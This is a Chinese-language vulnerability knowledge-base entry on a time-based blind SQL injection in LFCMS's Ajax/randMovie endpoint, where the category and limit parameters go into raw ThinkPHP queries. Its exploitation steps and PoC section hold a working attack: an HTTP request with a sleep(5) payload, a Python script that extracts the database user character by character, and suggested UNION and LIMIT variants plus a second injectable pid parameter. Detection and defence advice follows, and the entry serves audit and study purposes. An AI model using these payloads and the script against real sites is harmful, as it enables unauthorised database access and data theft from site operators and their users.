---
id: web-generic-sqli-lfcms-ajax-randmovie-limit-category-concat
title: LFCMS randMovie 模型把 limit/category 直接拼进 M()->query 原生 SQL：前台时间盲注拿数据库用户
type: scenario
domain: web
path: web/generic/sqli
technique: thinkphp-model-raw-query-param-concat-sqli
tags:
- web
- sqli
- php
- thinkphp
- lfcms
- time-blind
- raw-query
- code-audit
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-22'
updated: '2026-11-22'
verification:
  verified_by: verifier-V1009
  verified_at: '2026-11-22T22:58:13+08:00'
  notes: 已对照原文全文与图07/08/09/10核对：Ajax/randMovie 控制器与模型代码、category/limit 无引号拼接进 M()->query、正常 SQL 与 category=2 and sleep(5) 延迟、盲注脚本使用 select user() 并输出 root@localhost（图10）均一致。核对中修正：原文 randMovie 注入只 dump user()，库名 lfdycms 来自同文另一处 News id[alias] 注入（图07）；已把标题与正文中“拿库名与数据库用户”“database() 盲注输出 lfdycms”等表述改为 randMovie 拿 user()，并注明 lfdycms 出自另一入口。LFCMS 版本原文未标注，affected_versions 留空正确。未验证点：未复现 LFCMS；limit 位置注入为按代码推断、原文主要演示 category。
url: /docs/web/generic/sqli/web-generic-sqli-lfcms-ajax-randmovie-limit-category-concat/
draft: false
kb_aliases:
- LFCMS SQL注入
- randMovie 注入
- ThinkPHP M()->query 拼接注入
- limit category 注入
- 影视 CMS 前台注入
---

## 一句话结论

LFCMS 的 `AjaxController::randMovie()` 把 `I('limit')`、`I('category')` 原样传给 `Ajax` 模型的 `randMovie()`，后者把 `$category` 拼成 `and category=$category`、把 `$limit` 拼进 `LIMIT $limit`，整段交给 `M()->query()` 执行原生 SQL；两处都没有引号包裹或强制类型转换，未登录攻击者用 `category=2 and sleep(5)` 即可时间盲注，逐步取出 `user()`（原文输出 `root@localhost`）。

## 原理

- **入口**：控制器 `public function randMovie(){ $data=D('Ajax')->randMovie(I('limit'), I('category')); ... }`，`I()` 同时接受 GET/POST，前台可直接访问 `/index.php/Ajax/randMovie`。
- **危险拼接**：模型方法中 `if($category) { $type='and category='.$category; }`，随后执行
  ```php
  M()->query('SELECT * FROM `'.$prefix.'movie` AS t1 JOIN (SELECT ROUND(RAND() * (...)) AS idx) AS t2
              WHERE t1.id >= t2.idx '.$type.' ORDER BY t1.id LIMIT '.$limit);
  ```
  `$category` 在 `category=` 后未加引号，`$limit` 直接拼在 `LIMIT ` 后；`query()` 是 ThinkPHP 的原生 SQL 执行接口，不会像 `where()` 数组条件那样做字段校验/参数绑定。
- **为什么能注入**：`category=2 and sleep(5)` 使 WHERE 子句变为 `category=2 and sleep(5)`，数据库逐行求值触发延迟；`limit` 处在数字上下文，同样可用 `LIMIT 1 PROCEDURE ANALYSE(...)`、子查询或 `and` 条件构造（原文主要演示 category）。
- **盲注可行**：程序屏蔽了错误回显（关闭调试），无法用 updatexml/报错带数据；但 `if((ascii(substr((select user()),i,1))=j),sleep(5),0)` 让每个字符猜测对应一次 5 秒延迟，脚本按超时判定字符，逐位还原数据库用户（`root@localhost`）；原文同文另一处 News `id[alias]` 注入则盲注出了库名 `lfdycms`，与本卡入口不同。
- **同源 sink**：`PlayerController::down()` 调用 `movie` 模型的 `getPlayerUrl($pid)`，`pid` 同样直接拼接，可复用同一套盲注脚本；审计时关注“控制器 I() 参数 → 模型内字符串拼接 → M()->query()/execute()”的链路。
- **成立前提**：路由允许未登录访问该 AJAX 接口；数据库账号有对应查询权限（原文为 root）；没有 WAF/参数化中间层阻断 sleep 等函数。

## 触发条件

- LFCMS（ThinkPHP 3.2 系）前台可访问 `/index.php/Ajax/randMovie`。
- `limit`、`category` 参数被原样拼进 `M()->query()` 的原生 SQL，未加引号/未强制整型。
- 应用关闭调试、错误不回显时仍可用时间盲注；若回显可改为布尔/联合注入。
- 数据库用户具备读取系统库/表与执行 `sleep()` 的权限（原文 root）。

## 利用步骤

1. 访问正常接口 `GET /index.php/Ajax/randMovie?limit=1&category=2`，确认返回影片 JSON。
2. 注入 `category=2 and sleep(5)`，观察响应延迟 5 秒，确认 WHERE 子句可控。
3. 用时间盲注脚本逐字符猜解：`category=2 and if((ascii(substr((select user()),i,1))=j),sleep(5),0)`；命中时请求超时。
4. 将 `user()` 换成 `database()`、表名/列名/数据子查询继续 dump；原文 randMovie 脚本按超时判定字符，输出 `root@localhost`，库名 `lfdycms` 来自同文另一处 News `id[alias]` 注入。
5. 同法测试 `PlayerController::down` 的 `pid` 等同类拼接点，扩大利用面。

## PoC

```http
GET /index.php/Ajax/randMovie?limit=1&category=2%20and%20sleep(5) HTTP/1.1
Host: target
```

```text
后端实际执行：
SELECT * FROM `lf_movie` AS t1 JOIN (...) AS t2 WHERE t1.id >= t2.idx
 and category=2 and sleep(5) ORDER BY t1.id LIMIT 1
→ 响应延迟约 5 秒
```

```python
import requests
url = 'http://target/index.php/Ajax/randMovie?limit=1&category=2 and '
s = requests.session()
result = ''
for i in range(1, 50):
    for j in range(32, 127):
        payload = "if((ascii(substr((select user()),{},1))={}),sleep(5),0)".format(i, j)
        try:
            s.get(url + payload, timeout=5)
        except Exception:
            result += chr(j)
            print(result)
            break
# 原文 randMovie 输出 root@localhost；库名 lfdycms 来自同文 News id[alias] 注入的 database() 盲注
```

## 变体与关联

- 变体：`limit` 参数可直接影响 `LIMIT` 子句，可尝试 `LIMIT 1 PROCEDURE ANALYSE(extractvalue(...))` 类报错注入或 `LIMIT (子查询)`；不同 MySQL 版本可用手段不同。
- 变体：若接口回显数据，可将 `category` 改为 `2 UNION SELECT ...` 类联合注入；若只回显布尔差异则用布尔盲注。
- 同类 sink：[[web-generic-sqli-taocms-getlist-delist-update-multi-sink]]、[[web-generic-sqli-fastadmin-ajax-weigh-table-param-injection]]、[[web-generic-sqli-service-layer-table-sqlxt-concat-injection]]（“参数直接拼 SQL”的其它 CMS/框架实例）。
- 关联：[[web-generic-sqli-mysql-limit-procedure-analyse]]（LIMIT 位置注入的 MySQL 特性手法）。
- 审计要点：ThinkPHP 项目中搜索 `M()->query(`、`->execute(`、`where('...'.$x)` 等字符串拼接，回溯参数是否来自 `I()`/`$_GET`/`$_POST`。

## 检测与防御

- 防御：`limit` 强制 `intval()` 并限制范围；`category` 用 `intval()` 或参数绑定（`where('category=%d',$category)`）；禁止把请求参数拼接进 `M()->query()` 原生 SQL。
- 防御：数据库账号最小权限，禁用 FILE/系统库读取；生产关闭详细错误但保留慢查询/审计日志，异常 `sleep()` 调用可作为检测点。
- 检测：`randMovie` 等接口参数中出现 `sleep(`、`if(`、`substr(`、`ascii(`、空格与 SQL 关键字组合；同一 IP 对同一接口高频长耗时请求（时间盲注特征）。
- 检测：数据库慢查询日志中大量含 `sleep(5)` 的相似语句；WAF 对 `category`/`limit` 参数做 SQL 注入规则拦截。
